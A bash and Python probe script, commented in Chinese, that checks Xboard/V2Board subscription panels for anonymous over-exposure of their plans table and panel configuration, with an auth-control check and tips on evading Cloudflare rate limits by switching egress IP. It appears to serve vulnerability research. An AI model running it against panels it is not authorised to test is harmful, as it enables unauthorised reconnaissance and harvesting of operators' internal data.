#!/usr/bin/env bash
# Xboard / V2Board 系订阅面板 guest 面「按 DB model 全字段下发」探针
#   1) guest/plan/fetch 匿名返回 plans 表全列（含内部经营字段）
#   2) guest/comm/config 匿名返回面板配置，常带出非公开兄弟后端域名
# 只读 GET，不需要账号。Cloudflare 前置站点 ≥3s/请求，否则 /api/* 会被 TLS 重置(EOF)。
#
# 用法: bash xboard_guest_plan_full_schema_probe.sh https://panel.example.com

TARGET="${1:?usage: $0 https://panel.example.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
WORK="$(mktemp -d)"
J="$WORK/plan.json"; C="$WORK/comm_config.json"

echo "=== [0] 前端兜底基线（必做，排除 SPA 伪静态假阳性）==="
RAND="/zzz-not-exist-$RANDOM$RANDOM"
curl -sS -k -A "$UA" --max-time 20 -o "$WORK/root.html" -w 'root %{http_code} %{size_download}\n' "$TARGET/"
sleep 1
curl -sS -k -A "$UA" --max-time 20 -o "$WORK/rand.html" -w 'rand %{http_code} %{size_download}\n' "$TARGET$RAND"
sha256sum "$WORK/root.html" "$WORK/rand.html"
# 同 hash / 同长度 => SPA 兜底：任意路径都 200，后续判定只能看 JSON 业务响应

echo
echo "=== [1] 匿名取 plans 表（不带 Cookie/Token）==="
sleep 3
curl -sS -k -A "$UA" --max-time 25 -D "$WORK/plan.hdr" -o "$J" \
  "$TARGET/api/v1/guest/plan/fetch"
head -3 "$WORK/plan.hdr"; wc -c "$J"
python3 - "$J" <<'PY'
import json, sys
try:
    j = json.load(open(sys.argv[1], encoding='utf-8'))
except Exception as e:
    print('NOT JSON:', e); raise SystemExit
rows = j.get('data') or []
print('status =', j.get('status'), '| rows =', len(rows))
if not rows:
    raise SystemExit
cols = list(rows[0].keys())
print('cols =', len(cols))
INTERNAL = {
    'commission_price_rate','is_commission',
    'apple_product_id_month','apple_product_id_quarter','apple_product_id_year','app_month_price',
    'dy_limit_enable','peak_device_limit','peak_speed_limit','tcp_limit',
    'reset_price','inventory_limit','capacity_limit','traffic_price','device_price',
    'level_1_host','level_2_host','level_3_host',
    'created_at','updated_at',
}
leaked = sorted(INTERNAL & set(cols))
print('internal leaked =', leaked if leaked else 'none')
print('columns =', ','.join(cols))
for r in rows:
    print(' id=%s name=%s group_id=%s' % (r.get('id'), r.get('name'), r.get('group_id')))
PY
# 判据：200 + application/json + rows>0
#       + 列数明显超过公网价目页所需（标准版 20 余列；定制版本例 61 列）
#       + 出现内部经营字段（佣金率 / is_commission / IAP 商品号 / App 价 / 峰值限速 / 库存容量 / level_*_host / created_at）
#       => 字段级过度暴露成立

echo
echo "=== [2] 匿名取面板配置（兄弟后端域名线索）==="
sleep 3
curl -sS -k -A "$UA" --max-time 25 -o "$C" \
  "$TARGET/api/v1/guest/comm/config"
python3 - "$C" <<'PY'
import json, sys
try:
    d = json.load(open(sys.argv[1], encoding='utf-8')).get('data') or {}
except Exception as e:
    print('NOT JSON:', e); raise SystemExit
for k in ('app_name','app_description','app_url','logo','is_email_verify','is_recaptcha'):
    print('%-18s => %s' % (k, d.get(k)))
PY
# 判据：app_url / app_description / logo 指向非本域域名 => 记线索
#       这些域名通常未经授权，只登记不访问

echo
echo "=== [3] 鉴权对照（界定影响面只在 guest 面）==="
for p in /api/v2/admin/user/fetch /api/v2/user/info; do
  sleep 3
  curl -sS -k -A "$UA" --max-time 25 -o /dev/null -w "$p => %{http_code}\n" "$TARGET$p"
done
# 期望 403（管理端/用户端鉴权正常）；若 200 说明问题更大，需另立条目

echo
echo "=== 失败常见原因 ==="
# - 所有路径 200 且同长度：SPA 兜底，接口前缀不对或该站不是 Xboard 系
# - Cloudflare 累计约 60 次后 /api/* TLS EOF：加 sleep / 换出口 IP
# - 面板关闭 guest 面：plan/fetch 返回 404/403
# - 本机走 HTTP 代理：必须 --noproxy '*'，否则可能落到别的节点
# - 定制版裁剪了字段（只 20 余列标准字段）：仍可判，但价值低，参照 kb id=500 口径
exit 0